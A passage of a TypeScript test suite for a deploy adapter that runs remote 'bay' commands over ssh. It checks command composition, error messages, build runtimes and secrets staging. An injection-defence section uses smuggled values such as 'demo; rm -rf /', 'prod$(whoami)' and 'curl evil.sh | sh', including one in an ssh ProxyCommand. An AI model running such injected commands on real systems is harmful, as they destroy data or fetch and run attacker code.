import { readFile } from "node:fs/promises";

import { Alepha, AlephaError } from "alepha";
import { type BuildRuntimeDeclaration, buildOptions } from "alepha/cli";
import type { RunnerMethod } from "alepha/command";
import {
  FileSystemProvider,
  MemoryFileSystemProvider,
  MemoryShellProvider,
  ShellProvider,
} from "alepha/system";
import { afterEach, describe, expect, it } from "vitest";

import {
  ArchiveCompressor,
  MemoryArchiveCompressor,
} from "../../core/services/ArchiveCompressor.ts";
import { BayAdapter } from "../adapters/BayAdapter.ts";
import type { InfraContext } from "../adapters/InfraAdapter.ts";
import { bayEnvironmentOptionsSchema } from "../schemas/bayEnvironmentOptions.ts";
import { BAY_OWNED_SECRET_KEYS } from "../secretKeys.ts";

/**
 * These transport/secret tests model completed builds. The artifact preflight
 * is exercised on the real adapters in localDeployArtifacts.spec.ts.
 */
class ArtifactReadyBayAdapter extends BayAdapter {
  protected override async validateDeployArtifact(): Promise<void> {}
}

/**
 * Runs a task's handler straight through.
 *
 * What these tests are about is the command the adapter composes, not how the
 * step is reported.
 */
const run: RunnerMethod = (async (task: { handler: () => Promise<unknown> }) =>
  await task.handler()) as unknown as RunnerMethod;

const context = (
  overrides: Partial<InfraContext<any>> = {},
): InfraContext<any> =>
  ({
    project: "demo",
    env: "production",
    root: "/project",
    options: { host: "deploy@bay.example.com" },
    ...overrides,
  }) as unknown as InfraContext<any>;

const setup = async () => {
  const alepha = Alepha.create()
    // The one pack step that touches real files: the shell here is a fake, so
    // no tar was ever written for it to read.
    .with({ provide: ArchiveCompressor, use: MemoryArchiveCompressor })
    .with({ provide: FileSystemProvider, use: MemoryFileSystemProvider })
    .with({ provide: ShellProvider, use: MemoryShellProvider })
    .with({ provide: BayAdapter, use: ArtifactReadyBayAdapter });
  const fs = alepha.inject(MemoryFileSystemProvider);
  await fs.writeFile("/project/yarn.lock", "");
  // `alepha pack` is a recorded no-op under MemoryShellProvider, so the
  // artifact it "produced" has to exist for the deploy step to find it.
  await fs.writeFile("/project/demo-latest.tar.zst", "TARBALL");
  return {
    alepha,
    adapter: alepha.inject(BayAdapter),
    shell: alepha.inject(MemoryShellProvider),
    fs,
  };
};

/**
 * Exposes the protected `quote` method for a direct test.
 *
 * Every real caller pre-validates its arguments via `assertSafe` before they
 * ever reach `quote`, so its own escaping is unreachable from any behavioral
 * test in this file  -  this is the one test that would actually go red if the
 * escaping itself broke.
 */
class QuotingBayAdapter extends BayAdapter {
  public testQuote(value: string): string {
    return this.quote(value);
  }
}

/**
 * Exposes the three settings an environment variable can override.
 */
class SettingsBayAdapter extends BayAdapter {
  public testHost = this.host.bind(this);
  public testStack = this.stack.bind(this);
  public testSocket = this.socket.bind(this);
}

describe("BayAdapter  -  the host it deploys to", () => {
  it("refuses to guess when no host is configured", async () => {
    const { adapter } = await setup();

    await expect(
      adapter.authenticate(context({ options: {} }), run),
    ).rejects.toThrow(/No Bay host for environment "production"/);
  });

  it("names both fixes, so neither has to be guessed", async () => {
    const { adapter } = await setup();

    await expect(
      adapter.authenticate(context({ options: {} }), run),
    ).rejects.toThrow(/alepha\.config\.ts[\s\S]*BAY_HOST/);
  });

  it("takes $BAY_HOST over the config, so CI needs no edit", async () => {
    const { adapter, shell } = await setup();
    process.env.BAY_HOST = "ci@other.example.com";
    try {
      await adapter.authenticate(context(), run);
    } finally {
      delete process.env.BAY_HOST;
    }

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes ci@other.example.com bay apps list --json",
      ),
    ).toBe(true);
  });

  it("keeps the configured host, stack and socket when the variables are set but empty", () => {
    // What a CI job gets from `BAY_STACK: ${{ vars.BAY_STACK }}` when the
    // variable is not defined: an empty string, which is not an override.
    const adapter = Alepha.create().inject(SettingsBayAdapter);
    const ctx = context({
      env: "staging",
      options: {
        host: "deploy@bay.example.com",
        stack: "crm",
        socket: "/var/lib/bay/control.sock",
      },
    });
    // Restored, not deleted: a developer shell that exports one of these
    // would otherwise lose it for the rest of the worker.
    const names = ["BAY_HOST", "BAY_STACK", "BAY_SOCKET"] as const;
    const exported = names.map((name) => process.env[name]);
    for (const name of names) {
      process.env[name] = "";
    }
    try {
      expect(adapter.testHost(ctx)).toBe("deploy@bay.example.com");
      expect(adapter.testStack(ctx)).toBe("crm");
      expect(adapter.testSocket(ctx)).toBe("/var/lib/bay/control.sock");
    } finally {
      names.forEach((name, i) => {
        if (exported[i] === undefined) {
          delete process.env[name];
        } else {
          process.env[name] = exported[i];
        }
      });
    }
  });

  it("probes with `bay apps list`, which reaches the control socket, not `bay version`", async () => {
    // `version` is a local constant, printed without ever dialing the
    // control socket. Probing with it would prove only that ssh works and
    // `bay` is on PATH: a wrong `socket`, a missing group membership or a
    // stopped Bay would all survive it and only surface after a full build
    // and pack.
    const { adapter, shell } = await setup();

    await adapter.authenticate(context(), run);

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps list --json",
      ),
    ).toBe(true);
  });
});

describe("BayAdapter  -  what it refuses to put on a command line", () => {
  /*
    `ssh` joins its command arguments into ONE string and hands it to the
    remote login shell, so the local argv-array form protects nothing on the
    far side. A domain of "a.com; rm -rf /" would run as two commands.

    Every case below asserts `shell.calls` is EMPTY rather than just that a
    throw happened  -  a future refactor that validates after composing would
    still pass a throw-only assertion while having already built the string.
  */
  it("refuses an app name carrying a shell metacharacter", async () => {
    const { adapter, shell } = await setup();

    await expect(
      adapter.teardown(context({ project: "demo; rm -rf /" }), run),
    ).rejects.toThrow(AlephaError);
    expect(shell.calls).toHaveLength(0);
  });

  it("refuses an environment carrying a shell metacharacter", async () => {
    const { adapter, shell } = await setup();

    await expect(
      adapter.teardown(context({ env: "prod$(whoami)" }), run),
    ).rejects.toThrow(AlephaError);
    expect(shell.calls).toHaveLength(0);
  });

  it("refuses a domain carrying a shell metacharacter", async () => {
    const { adapter, shell } = await setup();

    await expect(
      adapter.deploy(
        context({
          options: {
            host: "deploy@bay.example.com",
            domain: "app.com; curl evil.sh | sh",
          },
        }),
        run,
      ),
    ).rejects.toThrow(AlephaError);
    expect(shell.calls).toHaveLength(0);
  });

  it("refuses a host that would be read as an ssh option", async () => {
    // Argument injection, not shell injection: a "host" of
    // -oProxyCommand=... is consumed by ssh itself, before any remote shell
    // exists. OpenSSH has no reliable `--`, so the pattern is the defence.
    const { adapter, shell } = await setup();

    await expect(
      adapter.authenticate(
        context({
          options: {
            host: "-oProxyCommand=curl evil.sh|sh",
          },
        }),
        run,
      ),
    ).rejects.toThrow(AlephaError);
    expect(shell.calls).toHaveLength(0);
  });

  it("refuses a wildcard domain rather than shipping one Bay cannot serve", async () => {
    // Bay answers ACME over HTTP-01 / TLS-ALPN, neither of which can prove a
    // wildcard. Passing it through would fail on the host with a certificate
    // error naming nothing about this config.
    const { adapter, shell } = await setup();

    await expect(
      adapter.deploy(
        context({
          options: {
            host: "deploy@bay.example.com",
            domain: "*.demo.example.com",
          },
        }),
        run,
      ),
    ).rejects.toThrow(AlephaError);
    expect(shell.calls).toHaveLength(0);
  });

  it("refuses a control socket path carrying a shell metacharacter", async () => {
    const { adapter, shell } = await setup();

    await expect(
      adapter.deploy(
        context({
          options: {
            host: "deploy@bay.example.com",
            socket: "/var/lib/bay/control.sock; rm -rf /",
          },
        }),
        run,
      ),
    ).rejects.toThrow(AlephaError);
    expect(shell.calls).toHaveLength(0);
  });

  it("names the value and the rule, not just 'invalid'", async () => {
    const { adapter } = await setup();

    await expect(
      adapter.teardown(context({ project: "demo; rm -rf /" }), run),
    ).rejects.toThrow(/demo; rm -rf \//);
  });
});

describe("BayAdapter  -  the deploy it composes", () => {
  it("pipes the packed artifact into `bay apps deploy -`", async () => {
    const { adapter, shell } = await setup();

    await adapter.deploy(context(), run);

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com " +
          "bay apps deploy - --name demo --env production --json",
      ),
    ).toBe(true);
  });

  it("sends the artifact bytes on stdin, not a path", async () => {
    const { adapter, shell } = await setup();

    await adapter.deploy(context(), run);

    const [call] = shell.getCallsMatching(/bay apps deploy -/);
    const sent = call.options.stdin as Uint8Array;
    expect(new TextDecoder().decode(sent)).toBe("TARBALL");
  });

  it("packs before it deploys, and refuses if nothing was produced", async () => {
    const { adapter, fs } = await setup();
    await fs.rm("/project/demo-latest.tar.zst");

    await expect(adapter.deploy(context(), run)).rejects.toThrow(
      /alepha pack. produced no/,
    );
  });

  it("packs under the platform name, not the package name", async () => {
    // `infra({ name })` is the identity the deploy side knows the app by,
    // and a workspace whose `package.json` is called something else is the
    // normal case, not an exotic one. The adapter used to let `pack` derive
    // the filename from `package.json` and then look for one built from
    // `ctx.project`: `pack` reported success and the deploy failed on a file
    // it never wrote.
    const { adapter, shell, fs } = await setup();
    await fs.writeFile(
      "/project/package.json",
      JSON.stringify({ name: "app" }),
    );
    await fs.writeFile("/project/capacity-latest.tar.zst", "TARBALL");

    await adapter.deploy(context({ project: "capacity" }), run);

    expect(shell.wasCalled("yarn alepha pack --name capacity")).toBe(true);
  });

  it("passes a configured domain", async () => {
    const { adapter, shell } = await setup();

    await adapter.deploy(
      context({
        options: {
          host: "deploy@bay.example.com",
          domain: "app.example.com",
        },
      }),
      run,
    );

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com " +
          "bay apps deploy - --name demo --env production --json --domain app.example.com",
      ),
    ).toBe(true);
  });

  it("repeats --domain for a comma-separated list", async () => {
    // An apex and its www are one site, and a value pasted out of a config
    // file arrives comma-separated. Bay accepts both shapes; sending one flag
    // per host is the one that cannot be misparsed.
    const { adapter, shell } = await setup();

    await adapter.deploy(
      context({
        options: {
          host: "deploy@bay.example.com",
          domain: "example.com, www.example.com",
        },
      }),
      run,
    );

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com " +
          "bay apps deploy - --name demo --env production --json " +
          "--domain example.com --domain www.example.com",
      ),
    ).toBe(true);
  });

  it("warns when Bay started the app on an empty database", async () => {
    // A failed auto-restore does not fail the deploy, and the URL is all this
    // keeps of the answer: without this, `up` finishes green on a recovered
    // host whose data never came back.
    const { alepha, adapter, shell } = await setup();
    shell.configure({
      outputs: {
        [[
          "ssh",
          "-o",
          "BatchMode=yes",
          "deploy@bay.example.com",
          "bay apps deploy - --name demo --env production --json",
        ].join(" ")]: JSON.stringify({
          url: "https://demo.bay.example.com/",
          warning: "demo/production started on an EMPTY database",
        }),
      },
    });
    const warnings: string[] = [];
    alepha.events.on("log:entry", (e) => {
      if (e.entry.level === "WARN") {
        warnings.push(e.entry.message);
      }
    });

    await adapter.deploy(context(), run);

    expect(warnings).toContain("demo/production started on an EMPTY database");
  });

  it("says where the APP_SECRET came from, and warns on a key minted over restored data", async () => {
    // The recovery test this came from reported identical data while every
    // MFA user was locked out, because nothing said the key was new.
    const { alepha, adapter, shell } = await setup();
    shell.configure({
      outputs: {
        [[
          "ssh",
          "-o",
          "BatchMode=yes",
          "deploy@bay.example.com",
          "bay apps deploy - --name demo --env production --json",
        ].join(" ")]: JSON.stringify({
          url: "https://demo.bay.example.com/",
          secretSource: "minted",
          warning:
            "demo/production runs on a NEW APP_SECRET over data restored from a backup that carried none",
        }),
      },
    });
    const lines: string[] = [];
    alepha.events.on("log:entry", (e) => {
      lines.push(`${e.entry.level} ${e.entry.message}`);
    });

    await adapter.deploy(context(), run);

    expect(lines).toContain("INFO APP_SECRET: minted");
    expect(lines).toContain(
      "WARN demo/production runs on a NEW APP_SECRET over data restored from a backup that carried none",
    );
  });

  it("returns the URL Bay reported", async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      outputs: {
        [[
          "ssh",
          "-o",
          "BatchMode=yes",
          "deploy@bay.example.com",
          "bay apps deploy - --name demo --env production --json",
        ].join(" ")]: JSON.stringify({ url: "https://demo.bay.example.com/" }),
      },
    });

    expect(await adapter.deploy(context(), run)).toBe(
      "https://demo.bay.example.com/",
    );
  });

  it("reports no URL rather than a link built from a non-JSON answer", async () => {
    // Anything but JSON means something other than `bay apps deploy` answered.
    // Turning that into a link is how `up` finishes green pointing at nothing.
    const { adapter, shell } = await setup();
    shell.configure({
      outputs: {
        [[
          "ssh",
          "-o",
          "BatchMode=yes",
          "deploy@bay.example.com",
          "bay apps deploy - --name demo --env production --json",
        ].join(" ")]: "-bash: bay: command not found",
      },
    });

    expect(await adapter.deploy(context(), run)).toBeUndefined();
  });
});

describe("BayAdapter  -  the control socket it can be told about", () => {
  /*
    A deploy user of the system Bay needs no `socket`: `bay` dials
    /run/bay/control.sock through the bay-control group. A Bay run in user
    mode by another account has its socket elsewhere, and a non-interactive
    ssh command reads no shell profile to export `BAY_SOCKET` from, so the
    adapter sets it in front of every `bay` command.
  */
  const socketContext = () =>
    context({
      options: {
        host: "deploy@bay.example.com",
        socket: "/var/lib/bay/control.sock",
      },
    });

  it("sets BAY_SOCKET in front of the deploy command when one is configured", async () => {
    const { adapter, shell } = await setup();

    await adapter.deploy(socketContext(), run);

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com " +
          "BAY_SOCKET=/var/lib/bay/control.sock bay apps deploy - --name demo --env production --json",
      ),
    ).toBe(true);
  });

  it("sets BAY_SOCKET in front of `bay apps list` and `bay apps remove` too", async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      outputs: {
        "ssh -o BatchMode=yes deploy@bay.example.com BAY_SOCKET=/var/lib/bay/control.sock bay apps list --json":
          "[]",
      },
    });

    await adapter.inspect(socketContext(), run);
    await adapter.teardown(socketContext(), run);

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com BAY_SOCKET=/var/lib/bay/control.sock bay apps list --json",
      ),
    ).toBe(true);
    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com BAY_SOCKET=/var/lib/bay/control.sock bay apps remove demo/production",
      ),
    ).toBe(true);
  });

  it("never puts BAY_SOCKET on `id -nG`, which is not a bay command", async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      outputs: {
        "ssh -o BatchMode=yes deploy@bay.example.com id -nG":
          "deploy docker bay-control",
        "ssh -o BatchMode=yes deploy@bay.example.com BAY_SOCKET=/var/lib/bay/control.sock bay apps list --json":
          "[]",
      },
    });

    await expect(adapter.login(socketContext(), run)).resolves.toBeUndefined();

    // The bare form, with no flag at all  -  not merely "some call happened".
    expect(
      shell.wasCalled("ssh -o BatchMode=yes deploy@bay.example.com id -nG"),
    ).toBe(true);
  });
});

describe("BayAdapter  -  what it says when ssh fails", () => {
  const failWith = async (message: string) => {
    const { adapter, shell } = await setup();
    shell.configure({
      errors: {
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps list --json":
          message,
      },
    });
    return adapter.authenticate(context(), run);
  };

  it("names the key when the host refused it", async () => {
    await expect(failWith("Permission denied (publickey).")).rejects.toThrow(
      /authorized_keys/,
    );
  });

  it("says to start Bay or set `socket`, not to fix group membership, when no Bay answers", async () => {
    // What `bay` says when the socket it dialed does not exist: a Bay that
    // is not running, or one in user mode under another account. Not a
    // group problem, which looks different (below) and gets other advice.
    await expect(
      failWith(
        "no Bay answers at /run/bay/control.sock: no such file or directory (is it running? BAY_SOCKET names another)",
      ),
    ).rejects.toThrow(
      /set `socket`[\s\S]*systemctl status bay|systemctl status bay[\s\S]*set `socket`/,
    );
  });

  it("names the PATH when bay is not installed for that user", async () => {
    await expect(failWith("bash: bay: command not found")).rejects.toThrow(
      /PATH/,
    );
  });

  it("also recognizes dash's 'not found' phrasing for a missing PATH entry", async () => {
    // dash's login shell says "bay: not found", never "command not found".
    await expect(failWith("bay: not found")).rejects.toThrow(/PATH/);
  });

  it("names the control group when the socket denies that specific user", async () => {
    // The failure that wastes an afternoon: the key works, the shell opens,
    // and Bay found the socket file (its directory is world-readable) but
    // refused to dial it for this user specifically. This wording is
    // identical to an SSH key refusal, so this fixture carries BOTH patterns
    // and would go red if the branches were checked in the other order (the
    // permission/publickey branch would win instead and report the wrong fix).
    await expect(
      failWith(
        "permission denied on /run/bay/control.sock: this user is not in the bay-control group",
      ),
    ).rejects.toThrow(/usermod -aG bay-control/);
  });

  it("names the Go Bay when the host still runs it", async () => {
    // The Go Bay prints its usage banner for every `bay apps ...` command it
    // does not know, which is all of them.
    await expect(
      failWith(
        "bay  -  Alepha application server (PoC)\n\n  bay serve   [--root DIR]",
      ),
    ).rejects.toThrow(/runs the Go Bay[\s\S]*install\.sh/);
  });

  it("names a missing socket, not a PATH problem", async () => {
    // Bay's wording carries "no such file or directory", so this fails if
    // the socket branch were checked after the generic PATH one.
    await expect(
      failWith(
        "no Bay answers at /var/lib/bay/wrong.sock: no such file or directory (is it running? BAY_SOCKET names another)",
      ),
    ).rejects.toThrow(/no Bay answers on the control socket/);
  });
});

describe("BayAdapter  -  inspect", () => {
  const listing = (body: string) => async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      outputs: {
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps list --json":
          body,
      },
    });
    return adapter.inspect(context(), run);
  };

  it("reads the canonical host out of `domains`, not the legacy `domain`", async () => {
    /*
      `state.App.Domains` is the live field  -  a list, canonical first, because
      an apex and its www are one site. `domain` is `LegacyDomain`, folded into
      `Domains` and cleared on load, so it is absent from anything a current
      Bay writes. Reading it reported `undefined` for every app.
    */
    const state = await listing(
      JSON.stringify([
        {
          name: "demo",
          env: "production",
          domains: ["demo.example.com", "www.demo.example.com"],
          release: "r-42",
        },
      ]),
    )();

    expect(state.workers).toEqual([
      {
        name: "demo/production",
        exists: true,
        detail: "demo.example.com",
        version: "r-42",
      },
    ]);
  });

  it("reports only this project and this environment", async () => {
    const state = await listing(
      JSON.stringify([
        {
          name: "demo",
          env: "staging",
          domains: ["s.example.com"],
          release: "r-1",
        },
        {
          name: "other",
          env: "production",
          domains: ["o.example.com"],
          release: "r-2",
        },
        {
          name: "demo",
          env: "production",
          domains: ["d.example.com"],
          release: "r-3",
        },
      ]),
    )();

    expect(state.workers).toHaveLength(1);
    expect(state.workers[0].version).toBe("r-3");
  });

  it("survives a Bay with nothing deployed", async () => {
    // Anything but an array is read as nothing deployed, never fed to
    // .filter, whose error would name neither Bay nor the host.
    const state = await listing("null")();

    expect(state.workers).toEqual([]);
  });

  it("reports empty resource lists rather than inventing them", async () => {
    // Bay provisions from the manifest and exposes no inventory. Synthesising
    // entries from the manifest would report intent as fact.
    const state = await listing("[]")();

    expect(state.databases).toEqual([]);
    expect(state.buckets).toEqual([]);
    expect(state.secrets).toEqual([]);
  });

  it("names the fix rather than printing a raw shell error when ssh itself fails", async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      errors: {
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps list --json":
          "Permission denied (publickey).",
      },
    });

    await expect(adapter.inspect(context(), run)).rejects.toThrow(
      /authorized_keys/,
    );
  });

  it("names the host rather than dying on a non-JSON answer", async () => {
    // A non-JSON answer means something other than `bay apps list` responded  -  a
    // login banner, a stray shell error. The same reasoning `deployedUrl`
    // already applies to `bay apps deploy`.
    await expect(listing("-bash: bay: command not found")()).rejects.toThrow(
      /bay apps list.*something other than JSON/,
    );
  });
});

describe("BayAdapter  -  teardown", () => {
  it("removes the app and says the data stayed behind", async () => {
    const { adapter, shell } = await setup();

    await adapter.teardown(context(), run);

    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps remove demo/production",
      ),
    ).toBe(true);
  });

  it("treats an app that was never deployed as done, not as a failure", async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      errors: {
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps remove demo/production":
          "no app demo/production on this Bay",
      },
    });

    await expect(adapter.teardown(context(), run)).resolves.toBeUndefined();
  });

  it("treats a genuine failure as a failure even when the app name contains '404'", async () => {
    // Bay echoes the app name back in its errors. A project legitimately
    // named "app404" must not have an unrelated removal failure misread as
    // "already removed" merely because its own name contains those digits.
    const { adapter, shell } = await setup();
    shell.configure({
      errors: {
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps remove app404/production":
          "failed to remove app404/production: internal server error",
      },
    });

    await expect(
      adapter.teardown(context({ project: "app404" }), run),
    ).rejects.toThrow(/ssh to deploy@bay\.example\.com failed/);
  });
});

describe("BayAdapter  -  login and logout", () => {
  it("confirms the group membership deploys actually depend on", async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      outputs: {
        "ssh -o BatchMode=yes deploy@bay.example.com id -nG":
          "deploy docker bay-control",
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps list --json":
          "[]",
      },
    });

    await expect(adapter.login(context(), run)).resolves.toBeUndefined();
  });

  it("earns its 'deploys will be accepted' claim with a real socket round trip", async () => {
    // `id -nG` alone cannot prove the socket is reachable  -  only a genuine
    // `bay apps list` call can. If `login` stopped calling it, this is the test
    // that would notice.
    const { adapter, shell } = await setup();
    shell.configure({
      errors: {
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps list --json":
          "permission denied on /run/bay/control.sock: this user is not in the bay-control group",
      },
      outputs: {
        "ssh -o BatchMode=yes deploy@bay.example.com id -nG":
          "deploy docker bay-control",
      },
    });

    await expect(adapter.login(context(), run)).rejects.toThrow(
      /usermod -aG bay-control/,
    );
    expect(
      shell.wasCalled(
        "ssh -o BatchMode=yes deploy@bay.example.com bay apps list --json",
      ),
    ).toBe(true);
  });

  it("says what to run when the key works but the group does not", async () => {
    const { adapter, shell } = await setup();
    shell.configure({
      outputs: {
        "ssh -o BatchMode=yes deploy@bay.example.com id -nG": "deploy docker",
      },
    });

    await expect(adapter.login(context(), run)).rejects.toThrow(
      /usermod -aG bay-control/,
    );
  });

  it("checks the group before asking bay anything", async () => {
    // Ordering is the point: checking membership directly with `id -nG` is
    // faster and more portable than a round trip to the control socket that
    // would only fail predictably, so it runs first.
    const { adapter, shell } = await setup();
    shell.configure({
      outputs: {
        "ssh -o BatchMode=yes deploy@bay.example.com id -nG": "deploy docker",
      },
    });

    await adapter.login(context(), run).catch(() => {});

    expect(shell.calls).toHaveLength(1);
    expect(shell.calls[0].command).toContain("id -nG");
  });

  it("refuses to logout, and names where the key actually lives", async () => {
    const { adapter } = await setup();

    await expect(adapter.logout(context(), run)).rejects.toThrow(
      /authorized_keys/,
    );
  });
});

describe("BayAdapter, the runtime it builds for", () => {
  /*
    `build` hardcodes the slice it wants.

    The hardcode is load-bearing: a workerd bundle is resolved against
    Cloudflare's export conditions and has no runnable entry point, so letting
    one reach Bay produces an app that deploys, never boots, and says only
    "never became ready". But an explicit flag OVERRIDES the workspace's own
    `alepha.config.ts`, so a site declaring itself static was silently built as
    a server and shipped a bundle Bay would try to spawn.

    ⚠️ It is `--runtime` now, not `--target`: the build is described by what it
    produces, and Bay wants exactly one node slice.
  */
  const buildWith = async (
    runtime?: BuildRuntimeDeclaration,
    bayRuntime?: "node" | "bun",
  ) => {
    // Its own container, and the store is mutated BEFORE the adapter is
    // injected  -  the order the previous version of this suite used, because
    // `$store` is resolved at injection.
    const alepha = Alepha.create()
      // The one pack step that touches real files: the shell here is a fake, so
      // no tar was ever written for it to read.
      .with({ provide: ArchiveCompressor, use: MemoryArchiveCompressor })
      .with({ provide: FileSystemProvider, use: MemoryFileSystemProvider })
      .with({ provide: ShellProvider, use: MemoryShellProvider })
      .with({ provide: BayAdapter, use: ArtifactReadyBayAdapter });
    const fs = alepha.inject(MemoryFileSystemProvider);
    await fs.writeFile("/project/yarn.lock", "");
    if (runtime) {
      alepha.store.mut(buildOptions, (current) => ({ ...current, runtime }));
    }
    const adapter = alepha.inject(BayAdapter);
    await adapter.build(
      context({
        options: { host: "deploy@bay.example.com", runtime: bayRuntime },
      }),
      run,
    );
    return alepha.inject(MemoryShellProvider);
  };

  it("should build a declared static site as static", async () => {
    const shell = await buildWith("static");

    expect(shell.wasCalled("yarn alepha build --runtime=static")).toBe(true);
  });

  it("should force node when nothing is declared", async () => {
    const shell = await buildWith();

    expect(shell.wasCalled("yarn alepha build --runtime=node")).toBe(true);
  });

  it("should build the bun slice when the environment asks for bun", async () => {
    const shell = await buildWith(["node", "workerd"], "bun");

    expect(shell.wasCalled("yarn alepha build --runtime=bun")).toBe(true);
  });

  it("should keep a static site static even when the environment asks for bun", async () => {
    const shell = await buildWith("static", "bun");

    expect(shell.wasCalled("yarn alepha build --runtime=static")).toBe(true);
  });

  it("should refuse to inherit a workerd declaration", async () => {
    const shell = await buildWith("workerd");

    expect(shell.wasCalled("yarn alepha build --runtime=node")).toBe(true);
  });

  /**
   * ⚠️ It narrows rather than passes through. A workspace declaring both
   * slices would pack the workerd half too: megabytes Bay never runs, in an
   * artifact it has to download and store.
   */
  it("should narrow a multi-slice declaration to the node slice", async () => {
    const shell = await buildWith(["node", "workerd"]);

    expect(shell.wasCalled("yarn alepha build --runtime=node")).toBe(true);
  });
});

describe("BayAdapter  -  the package manager it shells out to", () => {
  /*
    `yarn` was hardcoded in `build` and `pack`.

    Deploying an npm workspace therefore failed at the build step with yarn's
    own error  -  for one downstream app, a complaint about a missing lockfile
    entry, because the project has a `package-lock.json` and no `yarn.lock`.
    Nothing in the message mentioned Bay, the adapter, or that yarn was an
    assumption.
  */
  const withLockfile = async (lockfile: string) => {
    const alepha = Alepha.create()
      // The one pack step that touches real files: the shell here is a fake, so
      // no tar was ever written for it to read.
      .with({ provide: ArchiveCompressor, use: MemoryArchiveCompressor })
      .with({ provide: FileSystemProvider, use: MemoryFileSystemProvider })
      .with({ provide: ShellProvider, use: MemoryShellProvider })
      .with({ provide: BayAdapter, use: ArtifactReadyBayAdapter });
    const fs = alepha.inject(MemoryFileSystemProvider);
    await fs.writeFile(`/project/${lockfile}`, "");
    const adapter = alepha.inject(BayAdapter);
    await adapter.build(context(), run);
    return alepha.inject(MemoryShellProvider);
  };

  it("should use yarn for a yarn workspace", async () => {
    const shell = await withLockfile("yarn.lock");

    expect(shell.wasCalled("yarn alepha build --runtime=node")).toBe(true);
  });

  it("should run the binary, not a script, for an npm workspace", async () => {
    // Two ways to get this wrong, and the first fix hit the second: `npm
    // alepha …` is not a command, and `npm run alepha` looks for a
    // package.json SCRIPT by that name, which an app has no reason to declare.
    const shell = await withLockfile("package-lock.json");

    expect(shell.wasCalled("npx alepha build --runtime=node")).toBe(true);
  });

  it("should use pnpm exec for a pnpm workspace", async () => {
    const shell = await withLockfile("pnpm-lock.yaml");

    expect(shell.wasCalled("pnpm exec alepha build --runtime=node")).toBe(true);
  });

  it("should use bunx for a bun workspace", async () => {
    const shell = await withLockfile("bun.lock");

    expect(shell.wasCalled("bunx alepha build --runtime=node")).toBe(true);
  });
});

describe("BayAdapter  -  quoting", () => {
  it("round-trips a value containing a single quote", async () => {
    const alepha = Alepha.create()
      // The one pack step that touches real files: the shell here is a fake, so
      // no tar was ever written for it to read.
      .with({ provide: ArchiveCompressor, use: MemoryArchiveCompressor })
      .with({ provide: FileSystemProvider, use: MemoryFileSystemProvider })
      .with({ provide: ShellProvider, use: MemoryShellProvider })
      .with({ provide: BayAdapter, use: ArtifactReadyBayAdapter });
    const adapter = alepha.inject(QuotingBayAdapter);

    // `'\''` closes the quote, escapes a literal `'` outside it, and reopens
    // it  -  the only way to put a single quote inside single-quoted shell
    // text. Every real caller pre-validates before reaching this, so nothing
    // else in this file exercises the escaping itself.
    expect(adapter.testQuote("it's a test; rm -rf /")).toBe(
      "'it'\\''s a test; rm -rf /'",
    );
  });
});

describe("BayAdapter  -  the secrets that ride the deploy", () => {
  /**
   * A workspace whose `.env.production` holds what the author wrote in it.
   */
  const withEnvFile = async (body: string) => {
    const it = await setup();
    await it.fs.writeFile("/project/.env.production", body);
    return it;
  };

  /**
   * A built workspace whose `dist/manifest.json` declares these `$env` keys.
   *
   * This is what a CI runner has and a laptop usually does not: the artifact,
   * no `.env` file, and the secrets in the job environment.
   */
  const withManifest = async (envKeys: string[], file?: string) => {
    const it = await setup();
    await it.fs.writeFile(
      "/project/dist/manifest.json",
      JSON.stringify({
        manifestVersion: 2,
        runtimes: [{ runtime: "bun", entry: "index.bun.js" }],
        resources: {
          hasDatabase: false,
          hasBucket: false,
          hasAnalytics: false,
          hasKV: false,
          hasQueue: false,
          hasCron: false,
          hasWebSocket: false,
        },
        crons: [],
        project: "demo",
        secrets: envKeys.map((name) => ({ name })),
        variables: [],
      }),
    );
    if (file !== undefined) {
      await it.fs.writeFile("/project/.env.production", file);
    }
    return it;
  };

  const sentPayload = (shell: MemoryShellProvider): string => {
    const [call] = shell.getCallsMatching(/cat >/);
    if (!call) {
      // Said explicitly, because "nothing was pushed" is the failure these
      // tests exist to catch and a bare `undefined.options` names nothing.
      throw new AlephaError(
        "nothing was staged  -  no secrets file was written",
      );
    }
    return new TextDecoder().decode(call.options.stdin as Uint8Array);
  };

  /**
   * Runs `body` with these variables in `process.env`, and removes them again
   * whatever happens  -  a leaked one would silently change a later test.
   */
  const withProcessEnv = async (
    vars: Record<string, string>,
    body: () => Promise<unknown>,
  ) => {
    const previous = new Map(
      Object.keys(vars).map((key) => [key, process.env[key]]),
    );
    Object.assign(process.env, vars);
    try {
      await body();
    } finally {
      for (const [key, value] of previous) {
        if (value === undefined) {
          delete process.env[key];
        } else {
          process.env[key] = value;
        }
      }
    }
  };

  /**
   * The path `--secrets-file` was given, pulled back out of the deploy command.
   */
  const stagedPath = (shell: MemoryShellProvider): string => {
    const [call] = shell.getCallsMatching(/--secrets-file/);
    if (!call) {
      throw new AlephaError("the deploy carried no --secrets-file");
    }
    const path = /--secrets-file (\S+)/.exec(call.command)?.[1];
    if (!path) {
      throw new AlephaError(`no path after --secrets-file in: ${call.command}`);
    }
    return path;
  };

  /**
   * A workspace whose `bay apps deploy` fails with this message, whatever random
   * secrets path it happens to carry.
   *
